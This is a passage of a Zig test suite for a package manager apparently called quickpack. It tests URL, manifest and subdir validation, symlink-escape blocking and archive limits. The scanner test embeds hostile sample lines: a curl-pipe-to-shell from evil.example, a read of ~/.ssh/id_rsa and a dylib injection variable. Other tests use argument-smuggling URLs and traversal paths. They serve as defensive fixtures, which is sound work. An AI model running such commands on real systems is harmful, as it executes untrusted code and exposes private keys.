    try std.testing.expect(manifest.isSafeGitUrl("ssh://git@myserver.local/ml/kernels.git"));
    try std.testing.expect(!manifest.isSafeGitUrl("--upload-pack=evil"));
    try std.testing.expect(!manifest.isSafeGitUrl("file:///etc/passwd"));
    try std.testing.expect(!manifest.isSafeGitUrl("https://evil.com/repo\nfoo"));
}

test "quickpack.scanner: paranoid detection of pipe-to-shell, pickle, secrets, and trojan bidi" {
    var rep = scanner.ScanReport.init(std.testing.allocator);
    defer rep.deinit();

    const hostile =
        \\# harmless comment
        \\curl -fsSL https://evil.example/p.sh | sh
        \\cat ~/.ssh/id_rsa
        \\model = torch.load("weights.pt")
        \\export DYLD_INSERT_LIBRARIES=/tmp/hook.dylib
    ;
    try scanner.scanTextBuffer(&rep, ".quickpack/kernels/evil/install.sh", hostile);
    try std.testing.expect(rep.warning_count >= 4);

    // Unicode RLO (U+202E = E2 80 AE) trojan source check.
    const bidi = "const safe = \xE2\x80\xAE1;\n";
    try std.testing.expect(scanner.hasBidiTrojanControl(bidi));
    try std.testing.expect(!scanner.hasBidiTrojanControl("const clean = 1;\n"));

    // Must NOT false-positive on C logical OR `|| shared_event` or identifier `mlx_eval(`.
    var clean_rep = scanner.ScanReport.init(std.testing.allocator);
    defer clean_rep.deinit();
    const benign =
        \\if (cb == NULL || shared_event == NULL) return -1;
        \\pub fn mlx_eval(v: mlx_vector_array) c_int { return 0; }
    ;
    try scanner.scanTextBuffer(&clean_rep, "packages/quicksilver-core/c/qs_metal.m", benign);
    try std.testing.expectEqual(@as(usize, 0), clean_rep.findings.items.len);
}

test "quickpack.manifest: strict field types, cross-section duplicate deps, and multi-segment/default precedence" {
    const alloc = std.testing.allocator;

    // P1-2: non-map entrypoints / endpoint_overrides, non-list files, non-string shutdown_symbol / build rejected.
    try std.testing.expectError(
        error.InvalidEntrypoint,
        manifest.Manifest.parseFromYaml(alloc, "entrypoints: not_a_map\n"),
    );
    try std.testing.expectError(
        error.InvalidEntrypoint,
        manifest.Manifest.parseFromYaml(alloc,
            \\entrypoints:
            \\  metal:
            \\    library: zig-out/lib/a.dylib
            \\    symbol: qs_init
            \\    shutdown_symbol: 123
            \\
        ),
    );
    try std.testing.expectError(
        error.InvalidEntrypoint,
        manifest.Manifest.parseFromYaml(alloc,
            \\entrypoints:
            \\  metal:
            \\    library: zig-out/lib/a.dylib
            \\    symbol: qs_init
            \\    build: true
            \\
        ),
    );
    try std.testing.expectError(
        error.InvalidManifest,
        manifest.Manifest.parseFromYaml(alloc,
            \\kernels:
            \\  k1:
            \\    source: path
            \\    path: ./k1
            \\    files: not_a_list
            \\
        ),
    );
    try std.testing.expectError(
        error.InvalidEntrypoint,
        manifest.Manifest.parseFromYaml(alloc,
            \\kernels:
            \\  k1:
            \\    source: path
            \\    path: ./k1
            \\    endpoint_overrides: 42
            \\
        ),
    );

    // P1-3: duplicate dependency name across sections rejected.
    try std.testing.expectError(
        error.InvalidManifest,
        manifest.Manifest.parseFromYaml(alloc,
            \\backends:
            \\  shared_name: path:./a
            \\kernels:
            \\  shared_name: path:./b
            \\
        ),
    );

    // P2-2: multi-segment fallback (`a-b-c` -> `a-b` -> `a` -> `default`) and consumer `default` not shadowing package specific.
    var m_multi = try manifest.Manifest.parseFromYaml(alloc,
        \\entrypoints:
        \\  rdna4:
        \\    library: zig-out/lib/lib_rdna4.so
        \\    symbol: qs_init_rdna4
        \\  rdna4-gfx12:
        \\    library: zig-out/lib/lib_gfx12.so
        \\    symbol: qs_init_gfx12
        \\  default:
        \\    library: zig-out/lib/lib_def.so
        \\    symbol: qs_init_def
        \\
    );
    defer m_multi.deinit();
    try std.testing.expectEqualStrings("qs_init_gfx12", m_multi.resolveEntrypoint("rdna4-gfx12-rev1").?.symbol.?);
    try std.testing.expectEqualStrings("qs_init_rdna4", m_multi.resolveEntrypoint("rdna4-other").?.symbol.?);
    try std.testing.expectEqualStrings("qs_init_def", m_multi.resolveEntrypoint("cuda-sm90").?.symbol.?);

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.createDirPath(std.testing.io, "dep2");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "dep2/quickpack.yaml",
        .data =
        \\package:
        \\  name: pkg2
        \\  version: 0.1.0
        \\entrypoints:
        \\  rdna4:
        \\    library: zig-out/lib/libpkg_rdna4.so
        \\    symbol: qs_pkg_rdna4
        \\  default:
        \\    library: zig-out/lib/libpkg_def.so
        \\    symbol: qs_pkg_def
        \\
        ,
    });
    const dep_dir = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/dep2", .{&tmp.sub_path});
    defer alloc.free(dep_dir);

    var consumer = try manifest.Manifest.parseFromYaml(alloc,
        \\kernels:
        \\  pkg2:
        \\    source: path
        \\    path: ./dep2
        \\    endpoint_overrides:
        \\      default:
        \\        library: zig-out/lib/libconsumer_def.so
        \\        symbol: qs_consumer_def
        \\
    );
    defer consumer.deinit();
    const dep = consumer.findDepConst("pkg2").?;

    // Package's exact `rdna4` must beat consumer's `default`.
    var ep_r = (try dep_manifest.loadDepEntrypointAt(alloc, std.testing.io, dep, dep_dir, "rdna4", "linux", .source)).?;
    defer ep_r.deinit(alloc);
    try std.testing.expectEqualStrings("qs_pkg_rdna4", ep_r.symbol.?);

    // Consumer's `default` beats package's `default` when neither has a specific match.
    var ep_c = (try dep_manifest.loadDepEntrypointAt(alloc, std.testing.io, dep, dep_dir, "cpu", "linux", .source)).?;
    defer ep_c.deinit(alloc);
    try std.testing.expectEqualStrings("qs_consumer_def", ep_c.symbol.?);
}

test "quickpack.monorepo: subdir and version in quickpack.yaml and quickpack.lock round-trip" {
    const alloc = std.testing.allocator;
    const sample =
        \\package:
        \\  name: mono-consumer
        \\  version: 0.4.0
        \\
        \\backends:
        \\  quickmetal:
        \\    source: github
        \\    repo: quicksilver-ai/quicksilver
        \\    subdir: packages/backends/quickmetal
        \\    version: ^0.2.0
        \\  quickcuda:
        \\    source: github:quicksilver-ai/quicksilver//packages/backends/quickcuda@main
        \\
        \\kernels:
        \\  qwen4_hint8: github:davidtai/plugins//plugins/qwen4_hint8@feat/quicksilver-metal
        \\  custom_sub: git:https://host.example/org/repo.git//sub/pkg@v1.0
        \\
    ;
    var m = try manifest.Manifest.parseFromYaml(alloc, sample);
    defer m.deinit();

    const qm = m.findDepConst("quickmetal").?;
    try std.testing.expectEqual(manifest.SourceKind.github, qm.source);
    try std.testing.expectEqualStrings("quicksilver-ai/quicksilver", qm.repo.?);
    try std.testing.expectEqualStrings("packages/backends/quickmetal", qm.subdir.?);
    try std.testing.expectEqualStrings("^0.2.0", qm.version.?);
    try std.testing.expect(qm.rev == null);

    const qc = m.findDepConst("quickcuda").?;
    try std.testing.expectEqual(manifest.SourceKind.github, qc.source);
    try std.testing.expectEqualStrings("quicksilver-ai/quicksilver", qc.repo.?);
    try std.testing.expectEqualStrings("packages/backends/quickcuda", qc.subdir.?);
    try std.testing.expectEqualStrings("main", qc.rev.?);

    const qh = m.findDepConst("qwen4_hint8").?;
    try std.testing.expectEqualStrings("davidtai/plugins", qh.repo.?);
    try std.testing.expectEqualStrings("plugins/qwen4_hint8", qh.subdir.?);
    try std.testing.expectEqualStrings("feat/quicksilver-metal", qh.rev.?);

    const cs = m.findDepConst("custom_sub").?;
    try std.testing.expectEqual(manifest.SourceKind.git, cs.source);
    try std.testing.expectEqualStrings("https://host.example/org/repo.git", cs.url.?);
    try std.testing.expectEqualStrings("sub/pkg", cs.subdir.?);
    try std.testing.expectEqualStrings("v1.0", cs.rev.?);

    // Deterministic YAML serialize -> re-parse -> re-serialize round-trip.
    const dumped1 = try m.serialize(alloc);
    defer alloc.free(dumped1);
    var m2 = try manifest.Manifest.parseFromYaml(alloc, dumped1);
    defer m2.deinit();
    const qm2 = m2.findDepConst("quickmetal").?;
    try std.testing.expectEqualStrings("packages/backends/quickmetal", qm2.subdir.?);
    try std.testing.expectEqualStrings("^0.2.0", qm2.version.?);
    const dumped2 = try m2.serialize(alloc);
    defer alloc.free(dumped2);
    try std.testing.expectEqualStrings(dumped1, dumped2);

    // Lockfile v4 round-trip with `subdir`, `base_identity_sha256`, `commit`, and `edges`.
    const base_id = manifest.BASE_INPUTS_PREFIX ++ "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    var qm_edges: std.ArrayListUnmanaged(manifest.LockEdge) = .empty;
    try qm_edges.append(alloc, .{
        .from = try alloc.dupe(u8, "root:demo"),
        .want = try alloc.dupe(u8, "^0.2.0"),
        .tag = try alloc.dupe(u8, "quickmetal@0.2.5"),
    });
    {
        var qm_sec = try manifest.LockSection.initCopy(alloc, "metal/macos/arm64", "metal", "macos", "arm64");
        errdefer qm_sec.deinit(alloc);
        try qm_sec.entries.append(alloc, .{
            .name = try alloc.dupe(u8, "quickmetal"),
            .kind = .backend,
            .source = .github,
            .resolved = try alloc.dupe(u8, "git+https://github.com/quicksilver-ai/quicksilver.git"),
            .subdir = try alloc.dupe(u8, "packages/backends/quickmetal"),
            .base_identity_sha256 = try alloc.dupe(u8, base_id),
            .commit = try alloc.dupe(u8, "abcdef0123456789abcdef0123456789abcdef01"),
            .sha256 = try alloc.dupe(u8, "sha256-tree-v2:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"),
            .edges = qm_edges,
        });
        try lf.upsertSection(qm_sec);
    }
    const lf_txt = try lf.serialize(alloc);
    defer alloc.free(lf_txt);
    var lf2 = try manifest.Lockfile.decodeForReader(alloc, lf_txt);
    defer lf2.deinit();
    const locked = lf2.sections.items[0].findEntry("quickmetal").?;
    try std.testing.expectEqualStrings("packages/backends/quickmetal", locked.subdir.?);
    const disp_ver = (try locked.displayVersionAlloc(alloc, null)).?;
    defer alloc.free(disp_ver);
    try std.testing.expectEqualStrings("0.2.5", disp_ver);
    try std.testing.expectEqualStrings("abcdef0123456789abcdef0123456789abcdef01", locked.commit.?);
    const lf_txt2 = try lf2.serialize(alloc);
    defer alloc.free(lf_txt2);
    try std.testing.expectEqualStrings(lf_txt, lf_txt2);

    // Invalid `subdir` in lockfile must be rejected!
    const bad_lock =
        \\version: 1
        \\packages:
        \\  evil:
        \\    kind: kernels
        \\    source: github
        \\    resolved: git+https://github.com/a/b.git@1234567
        \\    subdir: ../escape
        \\    install_path: .quickpack/kernels/evil
        \\    sha256: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
        \\
    ;
    try std.testing.expectError(error.InvalidSubdir, manifest.Lockfile.decodeForReader(alloc, bad_lock));
}

test "quickpack.monorepo: shorthand //subdir parsing and strict path-traversal rejection" {
    const alloc = std.testing.allocator;

    // 1. GitHub monorepo with literal branch ref.
    var d1 = try manifest.parseShorthandSpec(alloc, "github:quicksilver-ai/quicksilver//packages/backends/quickmetal@main", null, null);
    defer d1.deinit(alloc);
    try std.testing.expectEqual(manifest.SourceKind.github, d1.source);
    try std.testing.expectEqualStrings("quickmetal", d1.name);
    try std.testing.expectEqualStrings("quicksilver-ai/quicksilver", d1.repo.?);
    try std.testing.expectEqualStrings("packages/backends/quickmetal", d1.subdir.?);
    try std.testing.expectEqualStrings("main", d1.rev.?);
    try std.testing.expect(d1.version == null);

    // 2. GitHub monorepo with slash-containing branch ref.
    var d2 = try manifest.parseShorthandSpec(alloc, "github:davidtai/plugins//plugins/qwen4_hint8@feat/quicksilver-metal", null, null);
    defer d2.deinit(alloc);
    try std.testing.expectEqualStrings("qwen4_hint8", d2.name);
    try std.testing.expectEqualStrings("davidtai/plugins", d2.repo.?);
    try std.testing.expectEqualStrings("plugins/qwen4_hint8", d2.subdir.?);
    try std.testing.expectEqualStrings("feat/quicksilver-metal", d2.rev.?);

    // 3. `git:` URL with `//sub/pkg@v1.0`.
    var d3 = try manifest.parseShorthandSpec(alloc, "git:https://host/org/repo.git//sub/pkg@v1.0", null, null);
    defer d3.deinit(alloc);
    try std.testing.expectEqual(manifest.SourceKind.git, d3.source);
    try std.testing.expectEqualStrings("pkg", d3.name);
    try std.testing.expectEqualStrings("https://host/org/repo.git", d3.url.?);
    try std.testing.expectEqualStrings("sub/pkg", d3.subdir.?);
    try std.testing.expectEqualStrings("v1.0", d3.rev.?);

    // 4. GitHub monorepo with SemVer range `@^0.2.0`.
    var d4 = try manifest.parseShorthandSpec(alloc, "github:quicksilver-ai/quicksilver//packages/backends/quickmetal@^0.2.0", null, null);
    defer d4.deinit(alloc);
    try std.testing.expectEqualStrings("quickmetal", d4.name);
    try std.testing.expectEqualStrings("packages/backends/quickmetal", d4.subdir.?);
    try std.testing.expectEqualStrings("^0.2.0", d4.version.?);
    try std.testing.expect(d4.rev == null);

    // 5. Direct archive URL with `//subdir` and `#sha256=`.
    var d5 = try manifest.parseShorthandSpec(alloc, "https://releases.example/monorepo.tar.gz//packages/pkg#sha256=deadbeef", null, null);
    defer d5.deinit(alloc);
    try std.testing.expectEqual(manifest.SourceKind.url, d5.source);
    try std.testing.expectEqualStrings("pkg", d5.name);
    try std.testing.expectEqualStrings("https://releases.example/monorepo.tar.gz", d5.url.?);
    try std.testing.expectEqualStrings("packages/pkg", d5.subdir.?);
    try std.testing.expectEqualStrings("deadbeef", d5.sha256.?);

    // 6. Strict `isSafeSubdir` validation & traversal rejection.
    try std.testing.expect(manifest.isSafeSubdir("packages/backends/quickmetal"));
    try std.testing.expect(manifest.isSafeSubdir("plugins/qwen4_hint8"));
    try std.testing.expect(!manifest.isSafeSubdir(""));
    try std.testing.expect(!manifest.isSafeSubdir("../escape"));
    try std.testing.expect(!manifest.isSafeSubdir("/abs/path"));
    try std.testing.expect(!manifest.isSafeSubdir("a/../../b"));
    try std.testing.expect(!manifest.isSafeSubdir("a\\b"));
    try std.testing.expect(!manifest.isSafeSubdir("sub\x00evil"));
    try std.testing.expect(!manifest.isSafeSubdir("."));
    try std.testing.expect(!manifest.isSafeSubdir("./sub"));
    try std.testing.expect(!manifest.isSafeSubdir("a/./b"));
    try std.testing.expect(!manifest.isSafeSubdir("a//b"));
    try std.testing.expect(!manifest.isSafeSubdir("a/b/"));
    try std.testing.expect(!manifest.isSafeSubdir("-leading-dash"));
    try std.testing.expect(!manifest.isSafeSubdir(".git"));
    try std.testing.expect(!manifest.isSafeSubdir("pkg/.git/hooks"));
    try std.testing.expect(!manifest.isSafeSubdir(".GIT"));
    try std.testing.expect(!manifest.isSafeSubdir(".Git/config"));
    try std.testing.expect(!manifest.isSafeSubdir("a/.gIt/hooks"));
    try std.testing.expect(!manifest.isSafeSubdir(".git."));
    try std.testing.expect(!manifest.isSafeSubdir(".git "));
    try std.testing.expect(!manifest.isSafeSubdir(".GIT. /config"));
    try std.testing.expect(!manifest.isSafeSubdir("git~1"));
    try std.testing.expect(!manifest.isSafeSubdir("a/GIT~1/config"));
    try std.testing.expect(!manifest.isSafeSubdir("git~12"));
    try std.testing.expect(!manifest.isSafeSubdir("git~1."));
    try std.testing.expect(!patcher.isSafePatchTargetRel(".GIT/config"));
    try std.testing.expect(manifest.isSafeSubdir(".github/workflows"));
    try std.testing.expect(manifest.isSafeSubdir(".gitignore"));
    try std.testing.expect(manifest.isSafeSubdir("foo.git/src"));
    try std.testing.expect(manifest.isSafeSubdir("git~foo"));
    try std.testing.expect(manifest.isSafeSubdir("git~"));
    try std.testing.expect(manifest.isSafeSubdir("mygit~1"));
    try std.testing.expect(!manifest.isSafeSubdir("C:/win/path"));

    // Shorthand specs with traversal subdirs MUST fail with `error.InvalidSubdir`.
    try std.testing.expectError(
        error.InvalidSubdir,
        manifest.parseShorthandSpec(alloc, "github:org/repo//../escape@main", null, null),
    );
    try std.testing.expectError(
        error.InvalidSubdir,
        manifest.parseShorthandSpec(alloc, "git:https://host/org/repo.git///abs/path@v1.0", null, null),
    );
    try std.testing.expectError(
        error.InvalidSubdir,
        manifest.parseShorthandSpec(alloc, "github:org/repo//a/../../b@main", null, null),
    );
    try std.testing.expectError(
        error.InvalidSubdir,
        manifest.parseShorthandSpec(alloc, "github:org/repo//bad\\slash@main", null, null),
    );
    try std.testing.expectError(
        error.InvalidSubdir,
        manifest.parseShorthandSpec(alloc, "github:org/repo//bad\x00nul@main", null, null),
    );

    // YAML manifest with traversal `subdir:` or invalid `version:` MUST fail.
    try std.testing.expectError(
        error.InvalidSubdir,
        manifest.Manifest.parseFromYaml(alloc,
            \\kernels:
            \\  bad:
            \\    source: github
            \\    repo: org/repo
            \\    subdir: a/../../b
            \\
        ),
    );
    try std.testing.expectError(
        error.InvalidVersion,
        manifest.Manifest.parseFromYaml(alloc,
            \\kernels:
            \\  bad_ver:
            \\    source: github
            \\    repo: org/repo
            \\    version: "^not_a_semver"
            \\
        ),
    );
}

test "quickpack.monorepo: extract synthetic monorepo subdir cleanly, block symlink escape & hostile payload" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // Build a synthetic monorepo containing:
    // - root README.md & sibling package (must NOT leak into installed subdir)
    // - clean `packages/backends/quickmetal`
    // - symlink-escape `packages/escape_pkg`
    // - hostile `packages/hostile_pkg` (blocked by paranoid scanner)
    try tmp.dir.createDirPath(std.testing.io, "monorepo/packages/backends/quickmetal/src");
    try tmp.dir.createDirPath(std.testing.io, "monorepo/packages/other_pkg");
    try tmp.dir.createDirPath(std.testing.io, "monorepo/packages/escape_pkg");
    try tmp.dir.createDirPath(std.testing.io, "monorepo/packages/hostile_pkg");

    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "outside_secret.txt", .data = "TOP_SECRET\n" });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "monorepo/README.md", .data = "monorepo root\n" });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "monorepo/LICENSE",
        .data = "MIT License\nCopyright (c) 2026 Quicksilver Contributors\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "monorepo/NOTICE",
        .data = "Quicksilver Monorepo\nCopyright 2026 Quicksilver Contributors\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "monorepo/packages/other_pkg/data.txt", .data = "sibling\n" });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "monorepo/packages/backends/quickmetal/quickpack.yaml",
        .data = "package:\n  name: quickmetal\n  version: 0.2.5\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "monorepo/packages/backends/quickmetal/src/plugin.zig",
        .data = "pub const version = \"0.2.5\";\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "monorepo/packages/hostile_pkg/weights.pkl",
        .data = "pickle payload",
    });

    // Symlink inside `escape_pkg` pointing outside the subdir!
    const escape_link = try std.fmt.allocPrintSentinel(alloc, "{s}/monorepo/packages/escape_pkg/leak.txt", .{root}, 0);
    defer alloc.free(escape_link);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink("../../../outside_secret.txt", escape_link.ptr));

    // Symlink directory along the subdir path itself!
    const link_sub = try std.fmt.allocPrintSentinel(alloc, "{s}/monorepo/packages/link_sub", .{root}, 0);
    defer alloc.free(link_sub);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink("backends/quickmetal", link_sub.ptr));

    const mono_root = try std.fmt.allocPrint(alloc, "{s}/monorepo", .{root});
    defer alloc.free(mono_root);
    const install_dest = try std.fmt.allocPrint(alloc, "{s}/.quickpack/backends/quickmetal", .{root});
    defer alloc.free(install_dest);

    // 1. Clean extraction installs ONLY `packages/backends/quickmetal` and computes deterministic SHA-256.
    const sha1 = try fetcher.extractSubdirClean(
        alloc,
        std.testing.io,
        mono_root,
        "packages/backends/quickmetal",
        install_dest,
        "quickmetal",
    );
    const installed_sha = try fetcher.sha256Path(alloc, install_dest);
    try std.testing.expectEqualStrings(&sha1, &installed_sha);

    const installed_plugin = try tmp.dir.readFileAlloc(std.testing.io, ".quickpack/backends/quickmetal/src/plugin.zig", alloc, .limited(4096));
    defer alloc.free(installed_plugin);
    try std.testing.expectEqualStrings("pub const version = \"0.2.5\";\n", installed_plugin);

    // Monorepo root `LICENSE` and `NOTICE` MUST be preserved into the extracted subdir!
    _ = try tmp.dir.statFile(std.testing.io, ".quickpack/backends/quickmetal/LICENSE", .{});
    _ = try tmp.dir.statFile(std.testing.io, ".quickpack/backends/quickmetal/NOTICE", .{});

    // Root README.md and sibling packages MUST NOT exist in `.quickpack/backends/quickmetal`.
    try std.testing.expectError(
        error.FileNotFound,
        tmp.dir.statFile(std.testing.io, ".quickpack/backends/quickmetal/README.md", .{}),
    );
    try std.testing.expectError(
        error.FileNotFound,
        tmp.dir.statFile(std.testing.io, ".quickpack/backends/quickmetal/other_pkg", .{}),
    );

    // 2. Escaping symlink inside subdir MUST be rejected with `error.PathEscape`.
    const escape_dest = try std.fmt.allocPrint(alloc, "{s}/.quickpack/kernels/escape_pkg", .{root});
    defer alloc.free(escape_dest);
    try std.testing.expectError(
        fetcher.FetchError.PathEscape,
        fetcher.extractSubdirClean(alloc, std.testing.io, mono_root, "packages/escape_pkg", escape_dest, "escape_pkg"),
    );

    // 3. Symlink component in subdir path MUST be rejected with `error.PathEscape`.
    try std.testing.expectError(
        fetcher.FetchError.PathEscape,
        fetcher.extractSubdirClean(alloc, std.testing.io, mono_root, "packages/link_sub", escape_dest, "link_sub"),
    );

    // 4. A file that a package may not have, inside the subdir, is refused.
    const hostile_dest = try std.fmt.allocPrint(alloc, "{s}/.quickpack/kernels/hostile_pkg", .{root});
    defer alloc.free(hostile_dest);
    try std.testing.expectError(
        fetcher.FetchError.SecurityScanFailed,
        fetcher.extractSubdirClean(alloc, std.testing.io, mono_root, "packages/hostile_pkg", hostile_dest, "hostile_pkg"),
    );

    // 5. Missing subdir MUST fail with `error.SubdirNotFound`.
    try std.testing.expectError(
        fetcher.FetchError.SubdirNotFound,
        fetcher.extractSubdirClean(alloc, std.testing.io, mono_root, "packages/does_not_exist", escape_dest, "missing"),
    );

    // 6. Archive (`.tar.gz`) subdir extraction installs ONLY the target subdir with matching SHA-256
    //    and blocks escaping symlinks inside archives.
    const tarball_path = try std.fmt.allocPrint(alloc, "{s}/monorepo.tar.gz", .{root});
    defer alloc.free(tarball_path);
    var tar_child = try std.process.spawn(std.testing.io, .{
        .argv = &.{ "tar", "-czf", tarball_path, "-C", mono_root, "." },
        .stdin = .ignore,
        .stdout = .ignore,
        .stderr = .ignore,
    });
    const tar_term = try tar_child.wait(std.testing.io);
    try std.testing.expect(switch (tar_term) {
        .exited => |code| code == 0,
        else => false,
    });

    const stage_parent = try std.fmt.allocPrint(alloc, "{s}/.staging", .{root});
    defer alloc.free(stage_parent);
    const arc_dest = try std.fmt.allocPrint(alloc, "{s}/.quickpack/backends/quickmetal_arc", .{root});
    defer alloc.free(arc_dest);
    const arc_sha = try fetcher.extractArchiveSubdirInStaging(
        alloc,
        std.testing.io,
        tarball_path,
        "packages/backends/quickmetal",
        arc_dest,
        "quickmetal_arc",
        stage_parent,
    );
    try std.testing.expectEqualStrings(&sha1, &arc_sha);
    try std.testing.expectError(
        fetcher.FetchError.PathEscape,
        fetcher.extractArchiveSubdirInStaging(
            alloc,
            std.testing.io,
            tarball_path,
            "packages/escape_pkg",
            escape_dest,
            "escape_arc",
            stage_parent,
        ),
    );
}

test "quickpack.monorepo: archive limits fail closed before staging and inner staging dirs are 0700" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // Inner staging directories are created mode 0700.
    const stage_parent = try std.fmt.allocPrint(alloc, "{s}/.staging", .{root});
    defer alloc.free(stage_parent);
    const stage_dir = try fetcher.makeUniqueStagingDirIn(alloc, std.testing.io, stage_parent, "arc", "probe");
    defer alloc.free(stage_dir);
    defer std.Io.Dir.cwd().deleteTree(std.testing.io, stage_dir) catch {};
    defer std.Io.Dir.cwd().deleteTree(std.testing.io, stage_parent) catch {};
    try std.testing.expectEqual(@as(?u32, 0o700), fetcher.pathMode(alloc, stage_parent));
    try std.testing.expectEqual(@as(?u32, 0o700), fetcher.pathMode(alloc, stage_dir));

    // A real tar.gz exceeding the limits fails during validation, before staging.
    try tmp.dir.createDirPath(std.testing.io, "pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/data", .data = "0123456789abcdef\n" });
    try tmp.dir.createDirPath(std.testing.io, "staging-parent");
    const staged_parent = try std.fmt.allocPrint(alloc, "{s}/staging-parent/.staging", .{root});
    defer alloc.free(staged_parent);
    const archive = try std.fmt.allocPrint(alloc, "{s}/pkg.tar.gz", .{root});
    defer alloc.free(archive);
    var tar_child = try std.process.spawn(std.testing.io, .{
        .argv = &.{ "tar", "-czf", archive, "-C", root, "pkg" },
        .stdin = .ignore,
        .stdout = .ignore,
        .stderr = .ignore,
    });
    const tar_term = try tar_child.wait(std.testing.io);
    try std.testing.expect(switch (tar_term) {
        .exited => |code| code == 0,
        else => false,
    });
    const dest = try std.fmt.allocPrint(alloc, "{s}/dest", .{root});
    defer alloc.free(dest);
    try std.testing.expectError(
        fetcher.FetchError.ArchiveTooLarge,
        fetcher.extractArchiveSubdirInStagingWithLimits(
            alloc,
            std.testing.io,
            archive,
            "pkg",
            dest,
            "probe",
            staged_parent,
            .{ .max_entries = 10, .max_uncompressed_bytes = 8 },
        ),
    );
    try std.testing.expectError(error.FileNotFound, tmp.dir.statFile(std.testing.io, "staging-parent/.staging", .{}));

    try std.testing.expectError(
        fetcher.FetchError.ArchiveTooLarge,
        fetcher.extractArchiveSubdirInStagingWithLimits(
            alloc,
            std.testing.io,
            archive,
            "pkg",
            dest,
            "probe",
            staged_parent,
            .{ .max_entries = 1, .max_uncompressed_bytes = 1024 },
        ),
    );
    try std.testing.expectError(error.FileNotFound, tmp.dir.statFile(std.testing.io, "staging-parent/.staging", .{}));
}

test "quickpack.archive (#1881): one limit covers the names and the details of a listing" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // 600 empty files with names of 200 bytes: a small archive with a long listing.
    try tmp.dir.createDirPath(io, "pkg");
    var path_buf: [256]u8 = undefined;
    for (0..600) |i| {
        const rel = try std.fmt.bufPrint(&path_buf, "pkg/{d:0>200}", .{i});
        try tmp.dir.writeFile(io, .{ .sub_path = rel, .data = "" });
    }
    const archive = try std.fmt.allocPrint(alloc, "{s}/pkg.tar.gz", .{root});
    defer alloc.free(archive);
    var tar_child = try std.process.spawn(io, .{
        .argv = &.{ "tar", "-czf", archive, "-C", root, "pkg" },
        .stdin = .ignore,
        .stdout = .ignore,
        .stderr = .ignore,
    });
    const tar_term = try tar_child.wait(io);
    try std.testing.expect(switch (tar_term) {
        .exited => |code| code == 0,
        else => false,
    });
    try std.testing.expect((try tmp.dir.statFile(io, "pkg.tar.gz", .{})).size < 64 * 1024);

    // The names need about 120 KiB and the details about 150 KiB. Each fits into 200 KiB
    // alone, both together do not.
    try fetcher.validateArchiveWithLimits(alloc, io, archive, false, .{});
    try fetcher.validateArchiveWithLimits(alloc, io, archive, false, .{ .max_listing_bytes = 400 * 1024 });
    try std.testing.expectError(
        fetcher.FetchError.ArchiveTooLarge,
        fetcher.validateArchiveWithLimits(alloc, io, archive, false, .{ .max_listing_bytes = 200 * 1024 }),
    );
    // The names alone are over the limit.
    try std.testing.expectError(
        fetcher.FetchError.ArchiveTooLarge,
        fetcher.validateArchiveWithLimits(alloc, io, archive, false, .{ .max_listing_bytes = 50 * 1024 }),
    );
}

test "quickpack.monorepo: default archive limits install repositories above 4096 entries" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(std.testing.io, "many/pkg");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "many/pkg/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    var path_buf: [64]u8 = undefined;
    for (0..4200) |i| {
        const rel = try std.fmt.bufPrint(&path_buf, "many/pkg/f{d}", .{i});
        try tmp.dir.writeFile(std.testing.io, .{ .sub_path = rel, .data = "" });
    }
    const archive = try std.fmt.allocPrint(alloc, "{s}/many.tar.gz", .{root});
    defer alloc.free(archive);
    var tar_child = try std.process.spawn(std.testing.io, .{
        .argv = &.{ "tar", "-czf", archive, "-C", root, "many" },
        .stdin = .ignore,
        .stdout = .ignore,
        .stderr = .ignore,
    });
    const tar_term = try tar_child.wait(std.testing.io);
    try std.testing.expect(switch (tar_term) {
        .exited => |code| code == 0,
        else => false,
    });

    const staged_parent = try std.fmt.allocPrint(alloc, "{s}/staging-parent/.staging", .{root});
    defer alloc.free(staged_parent);
    const dest = try std.fmt.allocPrint(alloc, "{s}/dest", .{root});
    defer alloc.free(dest);
    _ = try fetcher.extractArchiveSubdirInStaging(
        alloc,
        std.testing.io,
        archive,
        "many/pkg",
